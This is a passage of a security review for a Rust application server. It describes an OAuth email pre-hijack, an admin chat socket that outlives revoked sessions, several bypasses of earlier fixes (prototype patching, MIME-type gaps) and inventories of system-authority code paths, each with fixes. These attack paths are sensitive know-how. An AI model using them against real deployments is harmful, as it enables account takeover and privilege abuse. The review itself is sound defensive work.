**Fix.** In `user_fields`, refuse `ADMIN_ONLY_WRITE` fields unless the inviter is an admin, or run
the extras through `user_rows::check_insert` with the inviter's caller context.

### 41. High — account pre-hijack via signup and OAuth linking by email (verified)

**Attacker:** anonymous. Some app on the instance offers password signup (REST `signup` or the
Saltcorn-UI `/auth/signup` form), and some app offers an OAuth provider. Users are instance-wide.

**Path.** The attacker signs up as `victim@corp` with a password they choose. Signup does not check
the email (`crates/sc-api/src/rest/mod.rs:1166-1197`, `crates/sc-viewpattern/src/framework.rs:879-908`).
Later the victim uses "Sign in with Google/Microsoft". `account_for`
(`crates/sc-server/src/oauth.rs:738-783`) calls `load_user_by_email` and signs the victim into the
attacker's account. The attacker keeps password access and any session they hold, so they see
everything the victim later stores, buys or is granted. Invites and admin creation of that address
fail with "already exists", which nudges the admin to promote the attacker's account.

**Why existing guards don't stop it.** Fix #9 checks the *provider's* `email_verified`, not whether
the local account ever proved the address.

**Fix.** Keep a local `email_verified` flag. Password signup leaves it false; redeeming a reset or
invite link sets it. `account_for` refuses to link an unverified password account, or clears its
password and ends its sessions before linking. Requiring email confirmation on signup also closes it.

### 42. High — admin chat socket outlives the session (verified)

**Attacker:** anyone who once held an admin session: a stolen session, or an admin who has since
been demoted, disabled, force-logged-out or had their password reset.

**Path.** `agent_chat` (`crates/sc-server/src/router.rs:1006-1039`) resolves the session once, at
the handshake. `agent_chat_upgrade` (`crates/sc-server/src/chat.rs:130-150`) freezes the user as
`RunCaller::user(user)`. `chat()` (`:177` onward) runs a turn for every message for the life of the
socket and never re-reads the session. Tool gates read the frozen role
(`crates/sc-agent-builtins/src/coding.rs:720`), so shell, module install, copilot and host-code tools
stay available. Pings keep the socket open with no time limit.

**Why existing guards don't stop it.** Only the app live hub registers as a session listener
(`router.rs:248-250`). Logout, `forceLogoutUser`, disabling, demotion and password-reset session
deletion do not reach this socket. The documented "re-read within 60 s" therefore does not hold
for the most powerful route. The LSP, stream-observe and fit-progress sockets use the same
once-at-handshake pattern but offer no shell.

**Fix.** Register these sockets as `SessionListener`s and close them on `SessionEnded`. Re-check
`sessions.user_for(token)` plus the admin check before each turn and on a timer, as the live
socket's `recheck` does.

---

## Third review: below the bar, noted

Reported as Medium, which is below this review's bar. They are listed because they are gaps in
earlier fixes:

- **#30 bypass**: modules share a realm with unfrozen intrinsics. Patching `Map.prototype.set/get`
  captures every call token and defeats the `callOwners` check (`module-host.mjs:238-245,4967`).
  The Rust side (`sc-module/src/deno/worker.rs:395-405`) routes asks by token alone. Freeze the
  intrinsics before modules load (as `FREEZE_PRELUDE` does), and bind tokens to their module on
  the Rust side.
- **#32 bypass**: `call_api` / `view_app` loopback requests carry no `UNTRUSTED_ORIGIN` mark
  (`sc-server/src/requests.rs:69-100`). A write they cause can start a `trusted_input` `run_agent`
  trigger as `RunCaller::system()`.
- **#5 gap**: `SCRIPT_TYPES` (`sc-server/src/file_response.rs`) misses `text/x-javascript`,
  `application/x-ecmascript`, `text/javascript1.x` and others. IMAP sets an attachment's type from
  the sender, so such a file can be loaded as a same-origin script by an HTML injection (e.g. #36).
  Use an allow-list of inline-safe types instead.
- **#16 gap**: REST File-field upload (`sc-api/src/rest/mod.rs` `upload_inner`) runs
  `check_write`/`controls_build` only when the target already exists, so new `package.json` /
  `*.config.*` files can be created. This matters only if a File field's folder overlaps a source root.
- **REST embeds ignore the app's table subset** (`sc-api/src/rest/query.rs:375-389`). The target
  table's own read floor still applies.

## Third review: checked and found sound

- **Fixes 1–35** hold for the routes they name (apart from the gaps above), including #15's
  `admin_host_only` on every real admin route, #20/#21's `is_admin` requiring a trusted origin at
  every gate, #28's readable-only write responses and #31's canonical-path `.git` check.
- **Rendering**: Saltcorn-UI document, builder boot JSON, OAuth `leave_for`, Astro escaping and
  render cache (anonymous only, uncacheable on per-visitor reads, no `Set-Cookie`), `as_user_content`,
  CSP `frame-ancestors 'none'` on admin UIs, no `postMessage` handlers.
- **Data access**: REST/GraphQL/live hidden-column and Secret refusals, `write_as`, aggregates,
  datasets/analytics guard rewrite, history, RLS fail-closed, `TableHost::viewer_only` row reads.
- **Auth**: admin handoff, OAuth host binding and PKCE, password tokens, invite role rule, grant
  ceilings, session freshness, guest sessions app-scoped, WebSocket Origin checks, CSRF coverage.
- **Files**: `/files/serve` path checks and floors, traversal and symlink refusals, tus slots, agent
  file tools, admin file endpoints.
- **Integrations**: payment signatures and account binding, MCP, `fetch` SSRF fix, `is_public`,
  module webhooks, IMAP/SMTP target checks, ACME names, `trusted_proxies`.

## Third review: not covered in depth

- Vendored v1 List / Edit / Feed / Filter action routes (expected to share #37).
- How far code reaches after the #36 vm escape inside the view worker.
- TNEF `PR_ATTACH_MIME_TAG` against `as_user_content`'s essence parsing and its PDF exemption.
- Rust HTML in `sc-llm/listing.rs`, `sc-agent-builtins/http/document.rs`, `sc-email/mjml.rs`.
- Sync push, undo writes, `rest/custom.rs`, `calc_read.rs`.
- sc-cli remote commands.

## Third review: recommended order

1. #36 and #37 (v1 runtime: data as code, button floors and trigger authority), then #38.
2. #42 (admin socket revocation) and #41 (pre-hijack).
3. #39 (module-file ownership) and #40 (invite columns).
4. The noted Medium gaps.

## System-authority inventory (TODO-code-quality Q1.7)

Every place the server acts with admin authority that no signed-in admin gave it. Keep this list
current: a new entry is a decision someone should be able to review. Find them with
`grep -rn 'Authority::system(\|Unchecked::system(\|Scoped::system(' crates` (excluding tests),
plus the admin principals and the vouched callers listed after the table. `Unchecked::system` is
the same authority in the form the unchecked row layer takes (Q3.5, below).

`Authority::System` (`sc-catalog/src/caller.rs`) is the admin role with no user. On a
row-level-security table it sets `sc.role` to the admin's, so a system job sees every row. The
old `Option<&CallerContext>` with `None` silently failed closed on such a table, and that is how
"is this file still referenced?" could miss rows a policy hid from it.

| Crate / file | Reason (the `Authority::system` label) |
|---|---|
| sc-action `scheduler.rs` | scheduled trigger (the event has no caller) |
| sc-access `ownership.rs` | ownership check: read the existing row; read the row a formula decides (`Unchecked::system`) |
| sc-access `rows.rs` | file cleanup: is the file still referenced; remove the file a deleted row named (the raw store) (`Unchecked::system`) |
| sc-access `lib.rs` | row layer: count the rows a scan would read — the scan limit a text search or nearest-neighbour read checks before it runs as its caller (`Unchecked::system`) |
| sc-api `rest/custom.rs` | custom query: describe the columns of an admin-authored statement (prepared, not run; `Unchecked::system`) |
| sc-api `schema_edit.rs` | schema edit: check existing rows (an admin's schema batch; `Unchecked::system`) |
| sc-api `sync/device.rs` | sync: register the caller's device; look up the caller's device (filtered by the caller's id) (`Unchecked::system`) |
| sc-api `sync/pull.rs` | sync: record what the caller's device has applied (`Unchecked::system`) |
| sc-check `runner.rs` | checklist: delete the rows a step inserted (`Unchecked::system`) |
| sc-app `lib.rs` (`APP_SOURCES`) | an application's source store, which its build, scaffold, targets and catalogues read and write (an admin-started task; the raw file store, Q3.6) |
| sc-app `server_render.rs` | prerender: build static pages; refresh a static page (an admin-started build) |
| sc-auth `credits.rs` | credits ledger (internal table) |
| sc-auth `password_tokens.rs` | password token: spend (internal table) |
| sc-catalog `retention.rs` | retention: is the file still referenced |
| sc-catalog `sync.rs` | sync: read the change log; read the change-log watermark |
| sc-config `store.rs` | write configuration |
| sc-agent-builtins `files.rs` (`AGENT_FILE_SCOPE`) | agent file scope: the coding trait's raw store. The file tools bind the run's caller (`open_at`, `open_to_write`, a `CheckedStore`); `find`, `search`, `view_app`'s assets and the skill and script readers check the caller themselves; the shell, commits and checks are offered to an administrator's run only |
| sc-dataset `access.rs` | dataset reader: the driver it reads the rows its caller's floors and RLS context decide through |
| sc-live `docroom.rs` | live document: load the stored state; persist merged state (after the join's access check) (`Unchecked::system`) |
| sc-llm `storage.rs` | LLM usage and conversation storage |
| sc-module `credits.rs` | module credits: grant / revoke / set low-balance threshold (the module's declared permission) |
| sc-backup `restore.rs` | backup restore: read the accounts already here (`Unchecked::system`) |
| sc-backup `write.rs` | backup: count rows (`Unchecked::system`) |
| sc-backup `lib.rs` (`BACKUP_TASKS`) | writing or restoring a backup — every row and every stored file — for an administrator (behind an admin session) or their backup schedule (moved out of sc-server's `ADMIN_TASKS` with the backup code, Q5.5) |
| sc-server `lib.rs` (`ADMIN_TASKS`) | an administrator's task on the primary database or a raw file store, each behind an admin session: clear all, table rename, the user and checklist-user lists, system info, an application's translation catalogues |
| sc-server `models.rs` | Stan: read a model's program from its store (the raw file store) |
| sc-server `oauth.rs` | OAuth: store the tokens of a consent flow (`Unchecked::system`) |
| sc-viewpattern `library.rs`, `store.rs` | apply library updates; write view-pattern definitions |
| sc-sync `ledger.rs` (`INTERNAL_TABLES`) | source control: the deployment ledger (`_fd_deployments`) and the sync lock (`_fd_sync_lock`), written by a deploy or discard an administrator (or the operator) confirmed; module-private |
| sc-sync `link.rs` (`SYNC_STATE`) | source control: the sync link, its credential (an HTTPS token sealed with the instance key; a deploy key's path and public half) and the base (`_fd_sync`), written by an administrator's link, commit or deploy; module-private |
| sc-workflow `driver.rs` | workflow: record run state |
| `INTERNAL_TABLES` in the `lib.rs` of sc-action, sc-agent, sc-agent-builtins, sc-analytics, sc-api, sc-app, sc-auth, sc-check, sc-config, sc-dataset, sc-llm, sc-mcp, sc-model, sc-module, sc-stream, sc-viewpattern, sc-workflow | the crate's own tables (`_fd_*`, and `users` for sc-auth and sc-check's check users; sc-analytics' demo dataset; sc-api's change-log user names for the history reader and its PDF sealing keys, `_fd_pdf_seal_keys`): the one `Unchecked::system` each crate's stores reach `Catalog::primary` with, crate-private (Q3.5) |

**Admin principals (TODO-type-hardening H3.1, H3.3).** A `Principal` whose role is the
administrator's meets every floor, as the rule says, but it is not the admin proof: the unchecked
row layer (`sc_access::admin_access`, `Unchecked::admin`), an administrator's file binding and
`sc_dataset::Caller::admin` take an `sc_catalog::AdminPrincipal`, and the catalog's admin host and
the administrative tools take an `sc_catalog::ConsoleAdmin`. Each is made only by a named
constructor with a reason or the check behind it. Find them with
`grep -rn 'AdminPrincipal::\(vouched\|system\)(\|Principal::elevated(\|with_system_cause(\|ConsoleAdmin::\(at_console\|system\)(\|Caller::system(' crates`
(excluding tests); `admin_proofs_are_in_the_inventory` (sc-catalog `caller.rs`) fails when one
names a reason this list does not:

| Crate / file | Reason or `by` | What stands behind it |
|---|---|---|
| sc-server `admin_session.rs` (`Admin::principal`, `AdminSession::console`) | `ADMIN_SESSION` | `AdminSession::of_request`: admin host, an admin-scope live session, the admin role. `admin_caller` in `handlers/mod.rs` (the admin row endpoints, CSV and geo import / export, a trigger's test run, credits), `public_datasets.rs`, the view configurer (`handlers/views.rs`, `builder.rs`) and the analytics admin host (`analytics.rs`, `Caller::admin`) take it from the handler's `Admin`; a delegated `Admin` names its own `by` (below) |
| sc-server `mcp.rs` (`ToolContext::admin`) | `MCP_TOKEN` | an administrator's MCP token: minted by an administrator, checked on every request with its user's current role |
| sc-agent `agent_trait.rs` (`RunCaller::system`) | `SYSTEM_RUN` | an agent run nobody is chatting in that an administrator configured: a `trusted_input` trigger (sc-agent-builtins `run_agent.rs`), the operator's `feldspar eval` (sc-cli). A triggered, exposed or unvouched run has no `ConsoleAdmin`, so the server's own tools are withheld; an admin's console chat is `RunCaller::console` with the session's proof (sc-server `chat.rs`) |
| sc-server `module_agents.rs` (`authority`) | `MODULE_AGENT_RUN` | an agent run a module started for an administrator: only for a module an administrator granted `agents: console`, and only for an administrator calling the module's route on the admin host, or a run the module started later on behalf of such a run. The user is loaded again for every run and every drive, and one no longer an administrator gets their own authority without the console's |
| sc-action `action.rs` (`ActionContext::scoped`, `Principal::elevated`) | `TRIGGER_ACTION_RULE` | admin in the event user's name: a trigger is admin-authored configuration. The row actions (sc-action-builtins `rows_scope.rs`, `insert_row`, `update_rows`, `delete_rows`, `embed_rows`) read and write through it; the change log and events name the user who caused the run. Elevated over the event's caller (TODO-type-hardening H8.1), so on a table with row-level security the policies read the cause, and an event its write raises is caused by the cause |
| sc-catalog `caller.rs` (`Principal::system_for_trigger`) | `SYSTEM_TRIGGER_RULE` | a trigger a person approved to run as system (TODO-type-hardening H8.10): built only from an `ApprovedTrigger`, which only an approval whose hash matches the trigger's current configuration makes (`Trigger::system_state`, `TriggerDispatcher::system_state`). Its own statements see the system on RLS tables; its writes' events are still caused by the original cause. **Every approved trigger is an entry of this inventory**: `listTriggers` marks them (`system_state: approved`), with the approver and time |
| sc-action `action.rs` (`ActionContext::caller`, `with_system_cause`) | `NO_HUMAN_CAUSE` | an event with no human cause (`Event::system`): a scheduled or startup trigger, a stream element, a write or a run at the server's own authority. Its caller is nobody at the public role, caused by the system, so an action's admin authority over it is the system's on an RLS table too (§7.3a, H8.7) |
| sc-api `code_host/mod.rs` (`admin`, `Actor::Admin`), `code_host/files.rs` (`checked`), `rest/mod.rs` (`code_response`, a file a body serves as admin) | `CODE_ADMIN_RULE` | a code body's undelegated plan or `asAdmin()`: admin-authored configuration, in its event user's name, elevated over the body's caller (`Principal::elevated`, H8.1), so an RLS table's policies read the cause. A model write-back from a body shares the body's `Scoped` |
| sc-api `undo.rs` (`Reverser::context`, `writing_as_server`) | `SERVER_UNDO_RULE` | the `undo` action's `as_admin` setting, which an administrator turns on per trigger: only the write is raised, over the caller as its cause. The changeset must be the caller's own and of their session, `force` stays an administrator's, and a table with row-level security is written as the caller |
| sc-api `undo.rs` (`checking`) | `UNDO_CHECK_READ` | the existing-row reads a restore or an undo makes to decide; the write that follows is the caller's and is checked as theirs |
| sc-module `webhooks.rs` | `MODULE_WEBHOOK` | an installed module's webhook handler, `{ module, webhook }` as the writes' user; `db` confined to the module's tables (`ScopedTables`, no SQL, no `asUser`); `runTrigger` runs any trigger as admin, as a trigger's own action would (security review 2026-11 E5) |
| sc-module `lifecycle.rs` | `MODULE_HOOK` | an installed module's `on_application_deleted` hook, called by the server after an administrator deleted an application, `{ module, hook }` as the writes' user; `db` confined to the module's tables (`ScopedTables`); its `agents` and `apps` are a service's, held to the module's permissions |
| sc-module `services.rs` | `MODULE_SERVICE` | an installed module's service, `{ module, service }` as the writes' user; confined as a webhook is |
| sc-module `schema.rs` | `MODULE_SCHEMA_EDIT` | a module's schema edits (TODO ST1, the bundled `@feldspar/schema`), applied by `schema_edit` as `Editor::Delegated` (so never an RLS table's access settings): only from an action of a module an administrator granted the `schema` permission (`create`/`edit`/`drop` and a table-name prefix ending in `_`, on the Modules tab or by installing the bundled card), only when the trigger running it is admin-only (no `min_role`) so a caller an application let run a trigger cannot reach it, and only on tables under the prefix — never `_*`, `users`, the role and credit tables, a module's declared table, a provider's or another database's. Each applied batch is logged naming the module, its grant and the user whose event ran it |
| sc-cli `report.rs` (`access_report`) | `feldspar report access` | the operator reading the access records (one account's or one row's) with `feldspar report access` on the server, who already holds the database's credentials. It reads the same records as the admin screens (`AccessReader::admin`), writes nothing but its own `access_records_read` event (surface `cli`), and creates the empty records tables if no `serve` has yet |
| sc-server `lsp.rs` | `LSP_ROOT` | the IDE language server's store directory, behind the admin session the route admits (`Catalog::admin_file_store`, the only binding `CheckedStore::local_root` answers) |
| sc-server `terminal.rs` | `TERMINAL_ROOT` | the Claude Code terminal's store directory, behind the admin session the route admits (security review 2026-11 A2) |
| sc-server `uploads.rs` (`server_store`) | `uploads: the server's temporary upload folder` | resumable uploads' temporary folder (`TEMP_DIR`, admin-only), behind the upload record's application, slot and uploader check |
| sc-server `translations.rs` | `translations: extract a view's strings` | the translations screen (admin-only) reading a Saltcorn UI view's configuration |
| sc-model `source.rs` | `model: read its dataset (a fit or a prediction)` | `sc_dataset::Caller::system`: a model reads its training rows on the server's authority; fits are the admin's to start |
| sc-analytics `model_outputs.rs` | `analytics: render a model's fit output` | `sc_dataset::Caller::system`: a model's outputs are the admin's (the model editor is only in the unrestricted Analytics UI) |

The `Authority::system` sites added with them are in the table above's spirit and listed here:
sc-action-builtins `send_email.rs` (`send_email: read a configured attachment`), sc-module
`files.rs` (`MODULE_FILE_LABEL`, labelling a file in the module's own area) and sc-backup
`write.rs` (`backup: read every row of a table under row-level security`, the RLS context of a
backup's snapshot).

**People (TODO-type-hardening H8.5, H8.10).** On a table with row-level security only a person
changes its access settings, disables RLS or drops it, and only a person approves a trigger to
run as system (TECHNICAL_DESIGN §7.3a). The proof is an `sc_catalog::Editor` built from a
`Person` or an `Operator`; `Editor::Delegated` (an MCP client, an agent's `edit_schema`, an
endpoint called by an in-process tool layer through `Admin::delegated`) cannot make the
`RlsTableAccess` the change needs. Find the makers with
`grep -rn 'Person::in_admin_session(\|Operator::at_cli(' crates` (excluding tests);
`admin_proofs_are_in_the_inventory` checks them too:

| Crate / file | Reason or `by` | What stands behind it |
|---|---|---|
| sc-server `admin_session.rs` (`AdminSession::person`, `Admin::editor`) | `ADMIN_SESSION` | a browser's admin session on the admin host (`AdminSession::of_request`); a delegated `Admin` is `Editor::Delegated` with its own `by` |
| sc-cli `commands/backup.rs` | `restore` | the operator restoring a backup with `feldspar restore` on the server |
| sc-cli `commands/trigger.rs` | `trigger approve-system` | the operator approving a trigger's current configuration to run as system, with `feldspar trigger approve-system NAME` on the server (it prints what it approves) |
| sc-cli `commands/sync.rs` | `sync` | the operator deploying, committing or discarding application changes with `feldspar sync` on the server (a deploy prints its plan and applies it only with `--yes`) |
| sc-cli `commands/registry.rs` | `registry` | the operator saving one configuration entry with `feldspar registry put` / `delete` on the server (it prints the plan and applies it only with `--yes`) |

**Spawn authorities (TODO-type-hardening H4).** Every program the server starts goes through
`sc_proc::HostCommand` (or `sc_proc::Git`), which takes a sealed `SpawnAuthority`: an
`AdminProof`, an `OperatorCli` or a `SystemTask`, and logs it with each spawn. The console's proof
(`ConsoleAdmin::spawn_proof`) is the usual `AdminProof`: the IDE language server and terminal
(the route's `AdminSession`), the coding shell and named processes (`permit_shell` returns it),
the project's scripts, checks and formatter (`coding::host_code_proof`, and `after_tools`), and an
admin run's feature commit. The rest name a reason, found with
`grep -rn 'AdminProof::vouched(\|SystemTask::new(\|OperatorCli::new(' crates` (excluding tests);
`admin_proofs_are_in_the_inventory` checks them too:

| Crate / file | Reason or `by` | What stands behind it |
|---|---|---|
| sc-files `git.rs` | `GIT_OPERATION` | a git file-store operation (clone, pull, push, stage, commit, deploy key), reached through the admin file-store route and the administration MCP's store tools |
| sc-app `build.rs`, `build_cache.rs`, `scaffold/mod.rs` | `APP_BUILD` | an application build: an administrator's Build or IDE save, an admin agent's build or check tool (`coding::is_admin`), the boot rebuild, the CLI; the commands are the administrator's configuration. An IDE save installs with `--ignore-scripts` unless `install_scripts_on_save` is on |
| sc-module `install.rs` | `MODULE_INSTALL` | `npm install` / `uninstall` of a module: the Modules tab and the admin agent's `install_modules` (`permit_modules`) |
| sc-module `unsafe_modules.rs` | `UNSAFE_MODULE_SHELL` | a script an unsafe module's action runs (the bundled `@feldspar/bash`'s `run_bash_script`): only for a module whose package declares `feldspar.unsafe`, on a server the operator started with `FELDSPAR_ALLOW_UNSAFE_MODULES=1` (checked at install, at load and on every call); the script is the trigger's configuration, which an administrator wrote; cleared environment, a timeout (60 s, at most an hour), its own process group. The same module's agent skill (`run_bash`) runs a command the model wrote, locally or as `ssh -o BatchMode=yes … [user@]host "bash -s"` (the host and user checked so neither can be an ssh option; `SSH_AUTH_SOCK` passed on): its tools are offered and run only in a run whose caller is an administrator at the admin console (`RunCaller::console_admin`), in act mode, and the command runs on that administrator's `ConsoleAdmin::spawn_proof` rather than this reason |
| sc-python `env.rs` | `PYTHON_INSTALL` | `python -m venv` and `pip` for a Python module, from the same two places |
| sc-module `install.rs`, sc-python `env.rs` | `Node toolchain probe`, `Python toolchain probe` | `--version` probes for the Modules tab |
| sc-stan `process.rs` | `a Stan model fit (make, chains, stanc)` | a fit's compile, chains and `stanc`, in a scratch directory; bounded by the fit's own deadline and cancel |
| sc-agent-builtins `coding/shell.rs` | `container sandbox upkeep` | asking which container runtime is installed, whether the configured image is there, removing a container the run started |
| sc-agent-builtins `coding/header.rs` | `coding session header: git log` | the session header's `git log` over the scope, for any run (read-only, the program's own arguments) |
| sc-agent-builtins `coding/snapshot.rs` | `coding shell snapshot: git state` | a shell call's before-and-after git state (read-only) |
| sc-agent-builtins `coding/commit.rs` | `implement_feature: commit the run's paths` | a feature run with no administrator committing what it changed: git with hooks off, the message after `-m`, the paths after `--` |
| sc-server `terminal.rs` | `Claude Code version probe` | `claude --version` for the Development tab's status of the executable it found, with the terminal's environment |
| sc-server `browser/detect.rs`, `browser/driver.rs` | `browser sandbox check`, `browser watchdog` | the boot's sandbox check (a fixed page, a scratch profile); the watchdog that ends the browser after a killed server (`spawn_detached`) |
| sc-pdf `worker.rs` | `pdf worker` | the server's own executable run as `feldspar pdf-worker`, for one PDF job (merging, stamping, sealing, reading): fixed arguments and a private job directory, bounded by the job's deadline |
| sc-cli `setup.rs`, `eval.rs`, `cmdstan.rs` | `setup`, `eval`, `cmdstan install` | the operator's own CLI; `setup` and `eval` run at the operator's terminal (`operator_terminal`: their environment, stdin and process group) |

The one process not started by `sc-proc` is the headless browser, which chromiumoxide launches
itself with the server's environment (`browser/driver.rs`, the one `Browser::launch`, allowed by
name in `clippy.toml`'s list).

**Unchecked row access (TODO-code-quality Q3.5).** The row layer's operations that do not apply
a table's floors and ownership formula (`sc_access::rows`), `Catalog::provider`,
`Catalog::driver_for` and `Catalog::driver_named` take an `sc_catalog::Unchecked`; the catalog's
`database()` is crate-private (`driver_info` answers the dialect and capabilities, `is_connected`
whether a connection is up). An `Unchecked` is made by `Unchecked::system(reason)` (the table
above), `Unchecked::admin(&AdminPrincipal)` (an administrator's proof — the admin-proof table
above; an administrator meets every floor, so the check decides nothing) or
`Unchecked::vouched(principal, by)`, where a named check already decided. A
caller's rows otherwise go through `sc_access::Scoped`, whose operations are the ownership rule's.
Find the vouched ones with `grep -rn 'Unchecked::vouched(' crates`:

| Crate / file | `by` | The check that stands behind it |
|---|---|---|
| sc-access `ownership.rs` (`decided`) | `OWNERSHIP_RULE` | the `*_as` / `Scoped` function making the call has just compared the floor, evaluated the formula, or routes an RLS table's statement through its policies |
| sc-access `write_as.rs` | `RULE` | the REST write rule (`write_as::create` / `update` / `delete`), applied before each write |
| sc-api `rest/mod.rs` (`run_rls`) | `RLS_RULE` | the table is RLS-enabled: every statement runs in a caller-context transaction and the policies decide |
| sc-api `rest/mod.rs` (`download_ctx`, `upload_ctx`) | `REST_RULE` | the route's REST read or write rule (floor, then ownership formula), applied before the file route reads or attaches the row's file |
| sc-api `rest/mod.rs` (`run_custom`) | `CUSTOM_QUERY_RULE` | a custom SQL query: admin-authored, behind its endpoint's floor, run in the caller's context so an RLS table's policies decide (`run_in_context`) |
| sc-api `code_host/mod.rs` (`sql`) | `CODE_SQL_RULE` | a delegated `db.sql()`: the body's own SQL, which an administrator wrote, at the caller's role and user so an RLS table's policies decide (the admin's own `db.sql()` is `admin_access`) |
| sc-api `sync/push.rs` | `OWN_DEVICE` | the sync bookkeeping statements a push runs as its caller name only the caller's own device, looked up by the caller's id (`SharedTx::run`) |

`Catalog::primary`, `SharedTx::run`, `sc_catalog::run_in_context` and `run_in_context_read_only`
take an `Unchecked` too; `SharedTx::batch` (raw SQL) is crate-private. What a caller only needs to
know about the primary database is `Catalog::primary_info` / `primary_dialect`. Each crate's
internal stores reach the primary driver with the crate-private `INTERNAL_TABLES` token above,
rather than a token per statement.

**File stores (TODO-code-quality Q3.6).** `Catalog::file_store` and `require_file_store` (the raw
`Arc<dyn FileStore>`, whose operations check nobody) take an `Unchecked`; a route reaches a
caller's files through `Catalog::checked_file_store` or `sc_catalog::open_checked_store`, an
`sc_files::CheckedStore` with the caller bound. Its `readable` / `writable` grants are the proof
that `check_access` / `check_write` passed for one path, and the only way to that path's bytes;
`serve` hands the transport a `ServeFile` whose store is private. Whether a store is connected is
`has_file_store`. Two kinds of binding decide nothing and are listed here:

- **A store bound to the administrator**, who clears every rule: `Catalog::checked_file_store`
  with an `AdminPrincipal` or an `Authority::system`, or `Catalog::admin_file_store` (no floor
  read; the only binding `CheckedStore::local_root` answers). The sites are the admin proofs
  above (`CODE_ADMIN_RULE`, `LSP_ROOT`, `TERMINAL_ROOT`, the upload folder) and `send_email`'s
  attachments and a module's file labels. A binding reads its store's floor itself; there is no
  floor or `FileCaller` a caller can hand in (TODO-type-hardening H3.2).
- **A drop-box deposit** (`CheckedStore::deposit`): a new file where the caller may not otherwise
  write, because the route's own rule admitted them; replacing a file is a write and is checked.
  The REST provider's `File` upload (the table's write rule, `upload_inner`) and an application's
  upload slots (the slot's floor and hook, sc-server `uploads.rs`).
- **`sc_dataset::Caller::system(reason)`** and **`RunCaller::system()`**: in the admin-proof
  table above. The dataset caller is a view over a `Principal` (Q1.8, H3.4), and only these and
  `Caller::admin(&AdminPrincipal)` read with the administrator's authority.

**Admin authority handed to admin handlers without a browser session (Q2).** An admin endpoint's
handler is called only with an `sc_server::Admin` (`crates/sc-server/src/admin_session.rs`). It
comes from an `AdminSession` — admin host, live session issued on the admin host, admin role —
or from `Admin::delegated(user, by)`, where an in-process tool layer vouches for its own check.
Find them with `grep -rn 'Admin::delegated(' crates`:

| Crate / file | `by` | The check that stands behind it |
|---|---|---|
| sc-server `mcp.rs` (`EndpointTool::call`) | `mcp endpoint tool` | `sc_api::mcp::check_caller`: admin role, the endpoint's own requirement, the tag's grant |
| sc-server `mcp.rs` (`AdminHandlers::request`, behind every typed `AdminHost` method) | the `ConsoleAdmin`'s own `by` (`ADMIN_SESSION`, `MCP_TOKEN`, `SYSTEM_RUN`) | every `AdminHost` method takes a `ConsoleAdmin` (TODO-type-hardening H3.3), which the `sc_app::mcp` admin tools and `admin_copilot`'s publish get from `ToolContext::require_admin`; the named user is loaded again and must be an enabled administrator. `None` (a system run) only with `ConsoleAdmin::system` |

**Trust-boundary newtypes (TODO-code-quality Q4).** Values that cross a trust boundary are
types that only a named constructor makes; each constructor below is a promise the type cannot
check, so a new call is a decision to review. Find them with
`grep -rn 'TrustedHost::\(served\|configured\)\|TrustedSql::\(admin_authored\|composed\)\|PublicAddr::test_listener' crates`:

| Type (crate) | Made by | Where |
|---|---|---|
| `StorePath` (sc-files) | `StorePath::parse` — the one validator; `from_static` for a literal (panics on a bad one) | every `FileStore` method takes one; a route's text is parsed by `CheckedStore` / the access helpers (`AsStorePath`) |
| `TrustedHost` / `PublicBaseUrl` (sc-catalog) | `TrustedHost::configured` (base domain, admin host, `PublicOrigin`); `TrustedHost::served` (a `Host` the router matched: `router::served_host` behind `resolve_app`, `served_request_host` behind `is_served_host`) | password-reset and invitation links (`AppDirectory`), OAuth's callback and hand-off, an app request's `base_url` and an event's `app.url`, the builder's application address |
| `PublicAddr` (sc-net) | `PublicAddr::check`, `resolve_public`, `resolve_every_public`, `PublicResolver`; `PublicAddr::test_listener` only with the `test-listener` feature, which only dev-dependencies enable | `PublicClient` (the agent's `http` trait, `fetch` with a templated host, MCP without the private network); `SmtpMailer::pinned` (an SMTP override) |
| `Secret<T>` (sc-error) | deserialising, `Secret::new` / `From` at config and DB load | read with `expose()` where the credential is used and where storage or a backup writes it (`to_json`, `backup_db_connection_json`, the settings rows): grep `\.expose()` |
| `SafeHtml` (sc-expr) | `html::escape` (the one escape), `SafeHtml::trusted` for a literal | the template engine's HTML mode, the Saltcorn UI pages, the builder document, OAuth's hand-off page, plugin asset tags |
| `TrustedSql` (sc-query) | a `&'static str`; `TrustedSql::admin_authored` (a custom SQL query, `rest/custom.rs`; a code body's `db.sql()`, `code_host/plan.rs`); `TrustedSql::composed` (the program's own SQL around identifiers it quoted: sc-catalog `retention.rs`, `history.rs`, `sync.rs`; sc-api `history.rs`, `undo.rs`, `sync/push.rs`, `geo_import`; sc-analytics `demo.rs`; sc-migrate's runner and `ctx.query`) | `Statement::Raw`, which is never deserialised |
